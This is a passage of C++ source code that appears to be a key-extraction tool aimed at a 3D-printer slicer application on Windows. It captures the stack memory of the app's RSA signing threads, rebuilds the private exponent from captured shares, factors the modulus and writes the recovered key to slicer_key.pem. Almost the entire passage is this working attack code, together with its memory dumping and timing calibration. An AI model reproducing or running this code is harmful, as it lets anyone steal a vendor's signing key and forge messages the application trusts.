                for (uint32_t i = 0; i < np; ++i) std::fwrite(&ptrs[i], 1, 8, hf);
                for (uint32_t k = 0; k < nc; ++k) std::fwrite(&k, 1, 4, hf);
                for (const auto& vf : hframes)
                    for (uint32_t k = 0; k < nc; ++k) std::fwrite(vf[k].data(), 1, 256, hf);
                if (snap_len) std::fwrite(sign_snap2.data(), 1, snap_len, hf);
                std::fclose(hf);
                std::fprintf(stderr, "[exp-probe] dumped phase2 sign data -> %s (ptrs=%u frames=%u snap=%u)\n",
                             hp.c_str(), np, nf, snap_len);
            }
        }
    }
    }

    if (const char* dp = std::getenv("BBL_EXP_DUMP"); dp && dp[0]) {
        std::string base(dp);
        if (FILE* cf = std::fopen((base + "_appcert.pem").c_str(), "wb")) {
            std::fwrite(app_cert_pem.data(), 1, app_cert_pem.size(), cf); std::fclose(cf);
        }
        if (!complete_snap.empty()) {
            std::string path = base + "_caller0.bin";
            if (FILE* f = std::fopen(path.c_str(), "wb")) {
                std::fwrite(complete_snap.data(), 1, complete_snap.size(), f); std::fclose(f);
                std::fprintf(stderr, "[exp-probe] dumped caller -> %s (%zu bytes)\n", path.c_str(), complete_snap.size());
            }
        }
    }
    frame_stop.store(true, std::memory_order_relaxed);
    if (frame_thr.joinable()) frame_thr.join();
    if (frame_file) { std::fclose(frame_file); frame_file = nullptr; }
    trig_paused.store(false, std::memory_order_relaxed);
    stop.store(true);
    if (trig.joinable()) trig.join();
    if (bnctx) BN_CTX_free(bnctx);
    if (N) BN_free(N);
}


// ===========================================================================
// Production exponent-share capture: hold newly created signing workers,
// record their accumulator stack window from creation, reconstruct the ten
// exponent shares, factor the modulus, and emit the PKCS#1 PEM.
// ===========================================================================

struct ProdDescCand {
    std::vector<uint8_t> val;
    int slot = 0;
    int hi = 0;
    bool valid = false;
};

static std::string bn_key_le256(const BIGNUM* x) {
    unsigned char buf[256];
    BN_bn2lebinpad(x, buf, 256);
    return std::string(reinterpret_cast<const char*>(buf), 256);
}

static std::string bn_key_be256(const BIGNUM* x) {
    unsigned char buf[256];
    BN_bn2binpad(x, buf, 256);
    return std::string(reinterpret_cast<const char*>(buf), 256);
}

static BIGNUM* base_from_table_bytes(const uint8_t* tbl, size_t n,
                                     const BIGNUM* N, BN_CTX* ctx) {
    if (n < 16 * 256) return nullptr;
    std::vector<BIGNUM*> ent;
    ent.reserve(16);
    for (int i = 0; i < 16; ++i) {
        const uint8_t* p = tbl + (size_t)i * 256;
        if (is_zero_256(p)) { for (BIGNUM* b : ent) BN_free(b); return nullptr; }
        BIGNUM* e = bn_from_le256(p);
        if (!e || BN_is_zero(e) || BN_cmp(e, N) >= 0) {
            if (e) BN_free(e);
            for (BIGNUM* b : ent) BN_free(b);
            return nullptr;
        }
        ent.push_back(e);
    }
    BIGNUM* base = nullptr;
    bool ok = find_table_base(ent, N, ctx, &base);
    for (BIGNUM* b : ent) BN_free(b);
    if (!ok || !base) { if (base) BN_free(base); return nullptr; }
    return base;
}

static bool build_contribution_map(const BIGNUM* base, const BIGNUM* N, BN_CTX* ctx,
                                   std::unordered_map<std::string, uint32_t>& cmap,
                                   std::vector<std::string>& invpow) {
    cmap.clear();
    cmap.reserve(70000);
    invpow.clear();
    invpow.reserve(65536);
    BIGNUM* x = BN_new();
    BIGNUM* xi = BN_new();
    BIGNUM* invbase = BN_new();
    if (!x || !xi || !invbase) {
        if (x) BN_free(x);
        if (xi) BN_free(xi);
        if (invbase) BN_free(invbase);
        return false;
    }
    BN_one(x);
    BN_one(xi);
    if (!BN_mod_inverse(invbase, base, N, ctx)) {
        BN_free(x); BN_free(xi); BN_free(invbase);
        return false;
    }
    for (uint32_t C = 0; C < 65536; ++C) {
        cmap.emplace(bn_key_le256(x), C);
        invpow.push_back(bn_key_le256(xi));
        if (!BN_mod_mul(x, x, base, N, ctx) || !BN_mod_mul(xi, xi, invbase, N, ctx)) {
            BN_free(x); BN_free(xi); BN_free(invbase);
            return false;
        }
    }
    BN_free(x); BN_free(xi); BN_free(invbase);
    return true;
}

static bool reconstruct_chain_for_tid(DWORD tid,
                                      const std::vector<const HookMemRec*>& recs,
                                      const BIGNUM* N, const BIGNUM* base, BN_CTX* ctx,
                                      const std::unordered_map<std::string, uint32_t>& cmap,
                                      const std::vector<std::string>& invpow,
                                      BIGNUM** out_exp, BIGNUM** out_last,
                                      int* out_bits, int* out_ok, int* out_fails) {
    std::vector<uint64_t> anchors;
    for (const HookMemRec* rec : recs) {
        bool found = false;
        if (rec->got >= 256) {
            for (size_t off = 0; off + 256 <= rec->got; off += 4) {
                if (is_one_256(rec->data.data() + off)) {
                    uint64_t addr = rec->start + off;
                    if (std::find(anchors.begin(), anchors.end(), addr) == anchors.end())
                        anchors.push_back(addr);
                    found = true;
                }
            }
        }
        if (found) break;
    }
    auto attempt = [&](uint64_t absaddr, int max_k) -> bool {
        std::vector<std::string> vals;
        vals.reserve(recs.size());
        for (const HookMemRec* rec : recs) {
            if (rec->got < 256) continue;
            if (rec->start <= absaddr && absaddr + 256 <= rec->start + rec->got) {
                size_t off = (size_t)(absaddr - rec->start);
                std::string v(reinterpret_cast<const char*>(rec->data.data() + off), 256);
                if (vals.empty() || vals.back() != v) vals.push_back(std::move(v));
            }
        }
        size_t one_ix = vals.size();
        for (size_t i = 0; i < vals.size(); ++i) {
            if (vals[i].size() == 256 &&
                is_one_256(reinterpret_cast<const uint8_t*>(vals[i].data()))) {
                one_ix = i; break;
            }
        }
        if (one_ix >= vals.size()) return false;

        BIGNUM* last = BN_new();
        BIGNUM* exp = BN_new();
        BIGNUM* invlast = BN_new();
        BIGNUM* y = BN_new();
        BIGNUM* r = BN_new();
        BIGNUM* invcur = BN_new();
        BIGNUM* invc = BN_new();
        BIGNUM* verify = BN_new();
        BN_one(last); BN_zero(exp); BN_one(invlast);
        int accepted = 0, fails = 0;
        bool inv_failed = false;
        for (size_t i = one_ix; i < vals.size(); ++i) {
            BN_lebin2bn(reinterpret_cast<const uint8_t*>(vals[i].data()), 256, y);
            if (BN_cmp(y, last) == 0) continue;
            if (BN_is_zero(y) || BN_cmp(y, N) >= 0) { ++fails; continue; }
            BN_copy(invcur, invlast);
            int kfound = -1;
            uint32_t contrib = 0;
            for (int k = 0; k <= max_k; ++k) {
                if (!BN_mod_mul(r, y, invcur, N, ctx)) break;
                auto it = cmap.find(bn_key_le256(r));
                if (it != cmap.end()) { kfound = k; contrib = it->second; break; }
                if (k < max_k) BN_mod_sqr(invcur, invcur, N, ctx);
            }
            if (kfound >= 0) {
                BN_lshift(exp, exp, kfound);
                BN_add_word(exp, contrib);
                BN_copy(last, y);
                ++accepted;
                if (kfound < 64) g_khist[kfound].fetch_add(1, std::memory_order_relaxed);
                if (contrib >= invpow.size() ||
                    !BN_lebin2bn(reinterpret_cast<const uint8_t*>(invpow[contrib].data()), 256, invc) ||
                    !BN_mod_mul(invlast, invcur, invc, N, ctx)) {
                    inv_failed = true; break;
                }
            } else {
                ++fails;
            }
        }
        bool verified = false;
        if (!inv_failed && accepted >= 50 && BN_num_bits(exp) <= 2048 &&
            BN_mod_exp(verify, base, exp, N, ctx) == 1 && BN_cmp(verify, last) == 0) {
            verified = true;
        }
        if (verified) {
            *out_exp = exp; *out_last = last;
            *out_bits = BN_num_bits(exp); *out_ok = accepted; *out_fails = fails;
            BN_free(invlast); BN_free(y); BN_free(r); BN_free(invcur); BN_free(invc); BN_free(verify);
            return true;
        }
        BN_free(last); BN_free(exp); BN_free(invlast); BN_free(y);
        BN_free(r); BN_free(invcur); BN_free(invc); BN_free(verify);
        return false;
    };

    // Hook-stepped captures are dense (adjacent samples usually differ by a few
    // squarings). The cap is set well above the window's target gap so an
    // occasional large gap on an unseen machine still bridges rather than
    // dropping the whole chain; the load test keeps the typical gap small.
    for (size_t ai = 0; ai < anchors.size() && ai < 8; ++ai)
        if (attempt(anchors[ai], 48)) return true;
    return false;
}

struct ProdChain {
    DWORD tid = 0;
    BIGNUM* exp = nullptr;
    BIGNUM* last = nullptr;
    BIGNUM* nexp = nullptr;
    int bits = 0;
    int ok = 0;
    int fails = 0;
    unsigned ext_c = 0;
    bool matched = false;
    int hi = 0;
    bool hi_valid = false;
};

static void free_prod_chains(std::vector<ProdChain>& chains) {
    for (auto& c : chains) {
        if (c.exp) BN_free(c.exp);
        if (c.last) BN_free(c.last);
        if (c.nexp) BN_free(c.nexp);
        c.exp = c.last = c.nexp = nullptr;
    }
    chains.clear();
}

static bn::BigInt bignum_to_bigint(const BIGNUM* x) {
    int n = BN_num_bytes(x);
    if (n <= 0) return bn::BigInt();
    std::vector<uint8_t> be((size_t)n);
    BN_bn2bin(x, be.data());
    return bn::from_bytes_be(be.data(), be.size());
}

static std::vector<uint8_t> bn_bytes_be(const BIGNUM* x) {
    int n = BN_num_bytes(x);
    if (n <= 0) return std::vector<uint8_t>{0};
    std::vector<uint8_t> b((size_t)n);
    BN_bn2bin(x, b.data());
    return b;
}
static std::vector<uint8_t> der_len_bytes(size_t n) {
    std::vector<uint8_t> v;
    if (n < 0x80) { v.push_back((uint8_t)n); return v; }
    std::vector<uint8_t> tmp;
    while (n) { tmp.push_back((uint8_t)(n & 0xff)); n >>= 8; }
    v.push_back((uint8_t)(0x80 | tmp.size()));
    for (auto it = tmp.rbegin(); it != tmp.rend(); ++it) v.push_back(*it);
    return v;
}
static std::vector<uint8_t> der_int_bytes(const std::vector<uint8_t>& mag) {
    std::vector<uint8_t> body;
    if (!mag.empty() && (mag[0] & 0x80)) body.push_back(0x00);
    body.insert(body.end(), mag.begin(), mag.end());
    std::vector<uint8_t> v{0x02};
    auto l = der_len_bytes(body.size());
    v.insert(v.end(), l.begin(), l.end());
    v.insert(v.end(), body.begin(), body.end());
    return v;
}
static std::vector<uint8_t> der_bn_int(const BIGNUM* x) {
    return der_int_bytes(bn_bytes_be(x));
}
static std::vector<uint8_t> der_seq_bytes(const std::vector<uint8_t>& body) {
    std::vector<uint8_t> v{0x30};
    auto l = der_len_bytes(body.size());
    v.insert(v.end(), l.begin(), l.end());
    v.insert(v.end(), body.begin(), body.end());
    return v;
}
static std::string base64_enc(const std::vector<uint8_t>& in) {
    static const char* T =
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    std::string o; size_t i = 0;
    for (; i + 3 <= in.size(); i += 3) {
        uint32_t n = ((uint32_t)in[i] << 16) | ((uint32_t)in[i + 1] << 8) | in[i + 2];
        o += T[(n >> 18) & 63]; o += T[(n >> 12) & 63];
        o += T[(n >> 6) & 63];  o += T[n & 63];
    }
    if (in.size() - i == 1) {
        uint32_t n = (uint32_t)in[i] << 16;
        o += T[(n >> 18) & 63]; o += T[(n >> 12) & 63]; o += "==";
    } else if (in.size() - i == 2) {
        uint32_t n = ((uint32_t)in[i] << 16) | ((uint32_t)in[i + 1] << 8);
        o += T[(n >> 18) & 63]; o += T[(n >> 12) & 63]; o += T[(n >> 6) & 63]; o += "=";
    }
    return o;
}
static std::string pem_wrap_bytes(const char* label, const std::vector<uint8_t>& der) {
    std::string b = base64_enc(der), o;
    o += "-----BEGIN "; o += label; o += "-----\n";
    for (size_t i = 0; i < b.size(); i += 64) { o += b.substr(i, 64); o += "\n"; }
    o += "-----END "; o += label; o += "-----\n";
    return o;
}
static bool write_text_file(const std::string& path, const std::string& data) {
    FILE* f = std::fopen(path.c_str(), "wb");
    if (!f) return false;
    if (!data.empty()) std::fwrite(data.data(), 1, data.size(), f);
    std::fclose(f);
    return true;
}
static std::string bn_hex_lower(const BIGNUM* x) {
    char* h = BN_bn2hex(x);
    if (!h) return {};
    std::string r(h);
    OPENSSL_free(h);
    for (char& c : r) if (c >= 'A' && c <= 'F') c = (char)(c + ('a' - 'A'));
    return r;
}
static bool write_exp_pem_bn(const std::string& pem_path, const BIGNUM* N,
                             const BIGNUM* d, const BIGNUM* p, const BIGNUM* q,
                             const BIGNUM* dp, const BIGNUM* dq, BN_CTX* ctx) {
    BIGNUM* qinv = BN_new();
    if (!qinv) return false;
    bool inv_ok = BN_mod_inverse(qinv, q, p, ctx) != nullptr;
    if (!inv_ok) { BN_free(qinv); return false; }
    std::vector<uint8_t> body;
    auto app = [&](const std::vector<uint8_t>& v) { body.insert(body.end(), v.begin(), v.end()); };
    app(der_int_bytes(std::vector<uint8_t>{0x00}));              // version 0
    app(der_bn_int(N));
    app(der_int_bytes(std::vector<uint8_t>{0x01, 0x00, 0x01}));  // e = 65537
    app(der_bn_int(d)); app(der_bn_int(p)); app(der_bn_int(q));
    app(der_bn_int(dp)); app(der_bn_int(dq)); app(der_bn_int(qinv));
    BN_free(qinv);
    if (!write_text_file(pem_path, pem_wrap_bytes("RSA PRIVATE KEY", der_seq_bytes(body)))) {
        return false;
    }
    std::vector<uint8_t> rpk;
    { auto ni = der_bn_int(N);
      auto ei = der_int_bytes(std::vector<uint8_t>{0x01, 0x00, 0x01});
      rpk.insert(rpk.end(), ni.begin(), ni.end());
      rpk.insert(rpk.end(), ei.begin(), ei.end()); }
    std::vector<uint8_t> rsa_pub = der_seq_bytes(rpk);
    std::vector<uint8_t> bitstr{0x03};
    { std::vector<uint8_t> b{0x00};
      b.insert(b.end(), rsa_pub.begin(), rsa_pub.end());
      auto l = der_len_bytes(b.size());
      bitstr.insert(bitstr.end(), l.begin(), l.end());
      bitstr.insert(bitstr.end(), b.begin(), b.end()); }
    static const uint8_t kRsaAlgId[] = {
        0x30,0x0d,0x06,0x09,0x2a,0x86,0x48,0x86,0xf7,0x0d,0x01,0x01,0x01,0x05,0x00};
    std::vector<uint8_t> spki(kRsaAlgId, kRsaAlgId + sizeof kRsaAlgId);
    spki.insert(spki.end(), bitstr.begin(), bitstr.end());
    auto slash = pem_path.find_last_of("/\\");
    std::string dir = (slash == std::string::npos) ? "." : pem_path.substr(0, slash);
    std::string pub = dir + "/slicer_pubkey.pem";
    if (write_text_file(pub, pem_wrap_bytes("PUBLIC KEY", der_seq_bytes(spki))))
        std::fprintf(stderr, "[ info] slicer_pubkey.pem written: %s\n", pub.c_str());
    else
        std::fprintf(stderr, "[ warn] could not write slicer_pubkey.pem\n");
    return true;
}

static bool factor_and_write_exp_key(const BIGNUM* N, const BIGNUM* total,
                                     BN_CTX* ctx, const std::string& out_path,
                                     std::string& detail) {
    const uint32_t E = 65537;
    BIGNUM* t = BN_dup(total);
    BIGNUM* x = BN_new();
    BIGNUM* y = BN_new();
    BIGNUM* xm1 = BN_new();
    BIGNUM* g = BN_new();
    BIGNUM* nm1 = BN_new();
    BIGNUM* p = nullptr;
    BIGNUM* q = BN_new();
    BIGNUM* p1 = BN_new();
    BIGNUM* q1 = BN_new();
    BIGNUM* phi = BN_new();
    BIGNUM* gcdpq = BN_new();
    BIGNUM* lam = BN_new();
    BIGNUM* dpriv = BN_new();
    BIGNUM* dp = BN_new();
    BIGNUM* dq = BN_new();
    BIGNUM* prod = BN_new();
    BIGNUM* tmp = BN_new();
    BIGNUM* one = BN_new();
    BN_one(one);
    BN_copy(t, total);
    BN_mul_word(t, E);
    BN_sub_word(t, 1);
    int s = 0;
    while (!BN_is_odd(t)) { BN_rshift1(t, t); ++s; }
    BN_copy(nm1, N); BN_sub_word(nm1, 1);
    auto f_t0 = std::chrono::steady_clock::now();
    unsigned long tried_a = 0;
    for (unsigned long a = 2; a < 2000 && !p; ++a) {
        ++tried_a;
        BN_set_word(x, a);
        if (!BN_mod_exp(y, x, t, N, ctx)) break;
        BN_copy(x, y);
        if (BN_cmp(x, one) == 0 || BN_cmp(x, nm1) == 0) continue;
        for (int rr = 0; rr < s; ++rr) {
            BN_mod_sqr(y, x, N, ctx);
            if (BN_cmp(y, one) == 0) {
                BN_copy(xm1, x); BN_sub(xm1, xm1, one);
                BN_gcd(g, xm1, N, ctx);
                if (BN_cmp(g, one) > 0 && BN_cmp(g, N) < 0) p = BN_dup(g);
                break;
            }
            BN_copy(x, y);
        }
    }
    long long f_ms = (long long)std::chrono::duration_cast<std::chrono::milliseconds>(
        std::chrono::steady_clock::now() - f_t0).count();
    std::fprintf(stderr, "[exp-timing] factor_trial_ms=%lld tried_a=%lu s=%d\n", f_ms, tried_a, s);
    bool ok = false;
    if (p) {
        BN_div(q, nullptr, N, p, ctx);
        BN_mul(prod, p, q, ctx);
        if (BN_cmp(prod, N) == 0) {
            BN_copy(p1, p); BN_sub_word(p1, 1);
            BN_copy(q1, q); BN_sub_word(q1, 1);
            BN_mul(phi, p1, q1, ctx);
            BN_gcd(gcdpq, p1, q1, ctx);
            BN_div(lam, nullptr, phi, gcdpq, ctx);
            BN_mod(dpriv, total, lam, ctx);
            BN_copy(tmp, dpriv); BN_mul_word(tmp, E); BN_sub_word(tmp, 1);
            BN_mod(tmp, tmp, lam, ctx);
            BN_mod(dp, dpriv, p1, ctx);
            BN_mod(dq, dpriv, q1, ctx);
            ok = BN_is_zero(tmp) && !BN_is_zero(dpriv);
        }
    }
    if (!ok) {
        detail = "factoring or lambda consistency check failed";
    } else {
        auto slash = out_path.find_last_of("/\\");
        std::string dir = (slash == std::string::npos) ? std::string() : out_path.substr(0, slash + 1);
        std::string pem_path = dir + "slicer_key.pem";
        if (!write_exp_pem_bn(pem_path, N, dpriv, p, q, dp, dq, ctx)) {
            detail = "failed to write PEM";
            ok = false;
        } else {
            FILE* kf = std::fopen(out_path.c_str(), "w");
            if (kf) {
                std::string hN = bn_hex_lower(N), hd = bn_hex_lower(dpriv),
                            hp = bn_hex_lower(p), hq = bn_hex_lower(q),
                            hdp = bn_hex_lower(dp), hdq = bn_hex_lower(dq);
                std::fprintf(kf,
                    "# Slicer RSA-2048 private key - exponent-share capture (Windows)\n"
                    "N=%s\nE=65537\nd=%s\np=%s\nq=%s\ndp=%s\ndq=%s\n",
                    hN.c_str(), hd.c_str(), hp.c_str(), hq.c_str(), hdp.c_str(), hdq.c_str());
                std::fclose(kf);
                std::fprintf(stderr, "[exp-capture] key metadata -> %s\n", out_path.c_str());
            }
            std::fprintf(stderr, "[exp-capture] PKCS#1 key -> %s\n", pem_path.c_str());
            detail = "p*q==N, E*d==1 mod lambda";
        }
    }
    if (p) BN_free(p);
    BN_free(t); BN_free(x); BN_free(y); BN_free(xm1); BN_free(g); BN_free(nm1);
    BN_free(q); BN_free(p1); BN_free(q1); BN_free(phi); BN_free(gcdpq);
    BN_free(lam); BN_free(dpriv); BN_free(dp); BN_free(dq); BN_free(prod);
    BN_free(tmp); BN_free(one);
    return ok;
}

static bool recover_exp_key_from_memory(const BIGNUM* N, BN_CTX* ctx,
                                        const std::vector<std::vector<uint8_t>>& tables,
                                        const std::vector<std::vector<uint8_t>>& descs,
                                        const std::string& out_path,
                                        int* out_chains, std::string& detail) {
    for (int i = 0; i < 64; ++i) g_khist[i].store(0, std::memory_order_relaxed);
    auto rec_t0 = std::chrono::steady_clock::now();
    auto rec_ms = [&]() -> long long {
        return (long long)std::chrono::duration_cast<std::chrono::milliseconds>(
            std::chrono::steady_clock::now() - rec_t0).count();
    };
    // Distinct power-table bases observed while the signing workers ran.
    std::vector<BIGNUM*> bases;
    std::unordered_set<std::string> base_keys;
    for (const auto& tbl : tables) {
        if (tbl.size() < 4096) continue;
        BIGNUM* b = base_from_table_bytes(tbl.data(), tbl.size(), N, ctx);
        if (!b) continue;
        std::string k = bn_key_be256(b);
        if (base_keys.insert(k).second) bases.push_back(b);
        else BN_free(b);
    }
    std::fprintf(stderr, "[exp-capture] distinct power-table bases=%zu\n", bases.size());
    std::fprintf(stderr, "[exp-timing] bases_ms=%lld\n", rec_ms());
    std::fflush(stderr);

    // Descriptor final-power candidates (parsed once; BIGNUMs created per match).
    std::vector<ProdDescCand> desc_cands;
    for (const auto& d : descs) {
        if (d.size() < 10 * 0x120) continue;
        for (int j = 0; j < 10; ++j) {
            const uint8_t* s = d.data() + (size_t)j * 0x120;
            uint32_t lo = 0, hi_ = 0, cnt = 0;
            std::memcpy(&lo, s + 0x10, 4);
            std::memcpy(&hi_, s + 0x14, 4);
            std::memcpy(&cnt, s + 0x118, 4);
            if (is_zero_256(s + 0x18)) continue;
            BIGNUM* v = bn_from_le256(s + 0x18);
            if (!v) continue;
            bool lt_n = BN_cmp(v, N) < 0;
            BN_free(v);
            if (!lt_n) continue;
            ProdDescCand c;
            c.val.assign(s + 0x18, s + 0x118);
            c.slot = j; c.hi = (int)hi_;
            c.valid = (lo < 10 && (hi_ == 128 || hi_ == 512) && cnt == 1);
            desc_cands.push_back(std::move(c));
        }
    }
    std::fprintf(stderr, "[exp-capture] descriptor final candidates=%zu\n", desc_cands.size());
    std::fprintf(stderr, "[exp-timing] descs_ms=%lld\n", rec_ms());
    std::fflush(stderr);

    struct Group { DWORD tid; std::vector<const HookMemRec*> recs; };
    std::unordered_map<DWORD, std::vector<const HookMemRec*>> by_tid;
    for (const auto& rec : g_hookmem) by_tid[rec.tid].push_back(&rec);
    std::vector<DWORD> tids;
    for (const auto& kv : by_tid) tids.push_back(kv.first);
    std::sort(tids.begin(), tids.end());
    std::fprintf(stderr, "[exp-capture] hook records=%zu tids=%zu\n", g_hookmem.size(), tids.size());
    std::fprintf(stderr, "[exp-timing] hook_group_ms=%lld\n", rec_ms());
    std::fflush(stderr);

    for (BIGNUM* base : bases) {
        auto cm_t0 = std::chrono::steady_clock::now();
        std::unordered_map<std::string, uint32_t> cmap;
        std::vector<std::string> invpow;
        if (!build_contribution_map(base, N, ctx, cmap, invpow)) continue;
        long long cm_ms = (long long)std::chrono::duration_cast<std::chrono::milliseconds>(
            std::chrono::steady_clock::now() - cm_t0).count();
        std::vector<ProdChain> chains;
        auto ch_t0 = std::chrono::steady_clock::now();
        long long chain_total_ms = 0, match_total_ms = 0;
        {
            // Worker chains are independent: give each its own BN_CTX and share
            // the read-only contribution map, so the chains reconstruct in
            // parallel instead of one after another.
            struct TChain {
                DWORD tid = 0;
                BIGNUM* exp = nullptr;
                BIGNUM* last = nullptr;
                int bits = 0, ok = 0, fails = 0;
                bool rc_ok = false;
            };
            std::vector<TChain> tc(tids.size());
            // Resolve each worker's record list once; the map itself is not
            // touched from the reconstruction threads.
            std::vector<const std::vector<const HookMemRec*>*> tgroups(tids.size());
            for (size_t i = 0; i < tids.size(); ++i) {
                auto it = by_tid.find(tids[i]);
                tgroups[i] = (it != by_tid.end()) ? &it->second : nullptr;
            }
            std::atomic<size_t> next{0};
            const unsigned nthr = (unsigned)std::min<size_t>(tids.size(), 10);
            auto run = [&]() {
                BN_CTX* lctx = BN_CTX_new();
                if (!lctx) return;
                for (;;) {
                    size_t i = next.fetch_add(1, std::memory_order_relaxed);
                    if (i >= tids.size()) break;
                    TChain& t = tc[i];
                    t.tid = tids[i];
                    if (!tgroups[i]) continue;
                    t.rc_ok = reconstruct_chain_for_tid(tids[i], *tgroups[i], N, base, lctx,
                                                        cmap, invpow, &t.exp, &t.last,
                                                        &t.bits, &t.ok, &t.fails);
                }
                BN_CTX_free(lctx);
            };
            std::vector<std::thread> th;
            for (unsigned i = 0; i < nthr; ++i) th.emplace_back(run);
            for (auto& t : th) t.join();
            chain_total_ms = (long long)std::chrono::duration_cast<std::chrono::milliseconds>(
                std::chrono::steady_clock::now() - ch_t0).count();
            for (TChain& t : tc) {
                if (!t.rc_ok) continue;
                const DWORD tid = t.tid;
                BIGNUM* exp = t.exp;
                BIGNUM* last = t.last;
                const int bits = t.bits, ok = t.ok, fails = t.fails;
                auto mt_t0 = std::chrono::steady_clock::now();
                ProdChain c;
                c.tid = tid; c.exp = exp; c.last = last; c.bits = bits; c.ok = ok; c.fails = fails;
                BIGNUM* invlast = BN_new();
                BIGNUM* r = BN_new();
                BIGNUM* f = BN_new();
                BIGNUM* tmp = BN_new();
                bool have = false;
                unsigned bestC = 0;
                int bestHi = 0;
                bool bestValid = false;
                if (invlast && r && f && tmp && BN_mod_inverse(invlast, last, N, ctx)) {
                    for (const auto& cand : desc_cands) {
                        BN_lebin2bn(cand.val.data(), 256, f);
                        if (BN_cmp(f, N) >= 0) continue;
                        BN_mod_mul(r, f, invlast, N, ctx);
                        auto it = cmap.find(bn_key_le256(r));
                        if (it == cmap.end()) continue;
                        unsigned C = it->second;
                        BN_copy(tmp, exp); BN_add_word(tmp, C);
                        if (cand.valid && BN_num_bits(tmp) > 4 * cand.hi) continue;
                        if (!have || (cand.valid && !bestValid) ||
                            (cand.valid == bestValid && C < bestC)) {
                            have = true; bestC = C; bestHi = cand.hi; bestValid = cand.valid;
                        }
                    }
                }
                if (invlast) BN_free(invlast);
                if (r) BN_free(r);
                if (f) BN_free(f);
                if (tmp) BN_free(tmp);
                c.nexp = BN_dup(exp);
                if (have) {
                    c.matched = true; c.ext_c = bestC; c.hi = bestHi; c.hi_valid = bestValid;
                    BN_add_word(c.nexp, bestC);
                }
                match_total_ms += (long long)std::chrono::duration_cast<std::chrono::milliseconds>(
                    std::chrono::steady_clock::now() - mt_t0).count();
                chains.push_back(c);
            }
        }
        std::fprintf(stderr, "[exp-timing] cmap_ms=%lld reconstruct_ms=%lld match_ms=%lld\n",
                     cm_ms, chain_total_ms, match_total_ms);
        {
            char* bhx = BN_bn2hex(base);
            std::string h = bhx ? std::string(bhx) : std::string("?");
            if (bhx) OPENSSL_free(bhx);
            std::fprintf(stderr, "[exp-capture] base=%s chains=%zu\n",
                         h.size() > 16 ? h.substr(0, 16).c_str() : h.c_str(), chains.size());
        }
        if (chains.size() >= 10) {
            std::sort(chains.begin(), chains.end(), [](const ProdChain& a, const ProdChain& b) {
                if (a.ok != b.ok) return a.ok > b.ok;
                if (a.bits != b.bits) return a.bits > b.bits;
                return a.matched && !b.matched;
            });
            if (chains.size() > 10) chains.resize(10);
            BIGNUM* total = BN_new();
            BIGNUM* sumtmp = BN_new();
            BN_zero(total);
            for (auto& c : chains) {
                BN_add(sumtmp, total, c.nexp);
                BN_copy(total, sumtmp);
                if (c.matched) {
                    std::fprintf(stderr, "[exp-capture] share tid=%lu bits=%d ext=%u hi=%d ok=%d fails=%d\n",
                                 (unsigned long)c.tid, BN_num_bits(c.nexp), c.ext_c, c.hi, c.ok, c.fails);
                } else {
                    std::fprintf(stderr, "[exp-capture] share tid=%lu bits=%d ext=unmatched ok=%d fails=%d\n",
                                 (unsigned long)c.tid, BN_num_bits(c.nexp), c.ok, c.fails);
                }
            }
            std::fprintf(stderr, "[exp-timing] pre_factor_ms=%lld\n", rec_ms());
            auto fac_t0 = std::chrono::steady_clock::now();
            bool ok = factor_and_write_exp_key(N, total, ctx, out_path, detail);
            std::fprintf(stderr, "[exp-timing] factor_write_ms=%lld\n",
                         (long long)std::chrono::duration_cast<std::chrono::milliseconds>(
                             std::chrono::steady_clock::now() - fac_t0).count());
            BN_free(sumtmp);
            BN_free(total);
            if (ok) {
                *out_chains = (int)chains.size();
                free_prod_chains(chains);
                for (BIGNUM* b : bases) BN_free(b);
                std::fprintf(stderr, "[exp-timing] recovery_total_ms=%lld\n", rec_ms());
                return true;
            }
            std::fprintf(stderr, "[exp-capture] candidate base did not factor: %s\n", detail.c_str());
        }
        free_prod_chains(chains);
    }
    for (BIGNUM* b : bases) BN_free(b);
    if (detail.empty()) detail = "fewer than ten share chains reconstructed";
    return false;
}

// Load test: summarize the squaring-gap histogram collected during
// reconstruction and, from the window that produced it, recommend the window
// that would land the typical gap on kTargetGap squarings. Because gap count
// scales with the per-sample window and the measured machine's squaring rate,
// targeting a fixed gap is correct on any CPU: a fast machine is driven to a
// smaller window, a slow one to a larger window, with no hardcoded constant.
// Always logs the measurement; also writes it to BBL_EXP_KSTATS when set so a
// supervising process can read it across the capture child's teardown.
static void emit_kstats() {
    long total = 0;
    for (int i = 0; i < 64; ++i) total += g_khist[i].load(std::memory_order_relaxed);
    int k50 = 0, k90 = 0, kmax = 0;
    if (total > 0) {
        long acc = 0;
        for (int i = 0; i < 64; ++i) {
            const long h = g_khist[i].load(std::memory_order_relaxed);
            if (h > 0) kmax = i;
            acc += h;
            if (k50 == 0 && acc * 2 >= total) k50 = i;
            if (k90 == 0 && acc * 10 >= total * 9) k90 = i;
        }
    }
    int w = g_used_step_us.load(std::memory_order_relaxed);
    const int kTargetGap = 4;   // typical gap to aim for, well under the cap
    const int kMinW = 8, kMaxW = 40;
    int recommend = w;
    if (total > 0 && w > 0) {
        int basis = k90 > 0 ? k90 : (k50 > 0 ? k50 : 1);
        double scaled = (double)w * (double)kTargetGap / (double)basis + 0.5;
        recommend = (int)scaled;
        if (recommend < kMinW) recommend = kMinW;
        if (recommend > kMaxW) recommend = kMaxW;
    }
    std::fprintf(stderr,
                 "[exp-kstats] window_us=%d n=%ld k50=%d k90=%d kmax=%d recommended_step_us=%d\n",
                 w, total, k50, k90, kmax, recommend);
    std::fflush(stderr);
    if (const char* kp = std::getenv("BBL_EXP_KSTATS")) {
        if (kp[0]) {
            FILE* kf = std::fopen(kp, "w");
            if (kf) {
                std::fprintf(kf,
                             "window_us=%d\nn=%ld\nk50=%d\nk90=%d\nkmax=%d\nrecommended_step_us=%d\n",
                             w, total, k50, k90, kmax, recommend);
                std::fclose(kf);
            }
        }
    }
}

ExpCaptureResult capture_exp_shares_and_recover(const std::string& app_cert_pem,
                                                const std::function<void()>& trigger,
                                                int seconds,
                                                const std::string& out_path) {
    ExpCaptureResult res;
    BIGNUM* N = modulus_from_app_cert_pem(app_cert_pem);
    BN_CTX* bnctx = BN_CTX_new();
    if (!N || !bnctx) {
        res.detail = "invalid app certificate or BN context";
        if (N) BN_free(N);
        if (bnctx) BN_CTX_free(bnctx);
        return res;
    }
    std::fprintf(stderr, "[exp-capture] modulus=%d bits\n", BN_num_bits(N));

    struct StackInfo { uint64_t lo = 0, hi = 0; size_t size = 0; };
    auto list_stacks = [&]() {
        std::vector<StackInfo> out;
        auto ts = enumerate_thread_stacks();
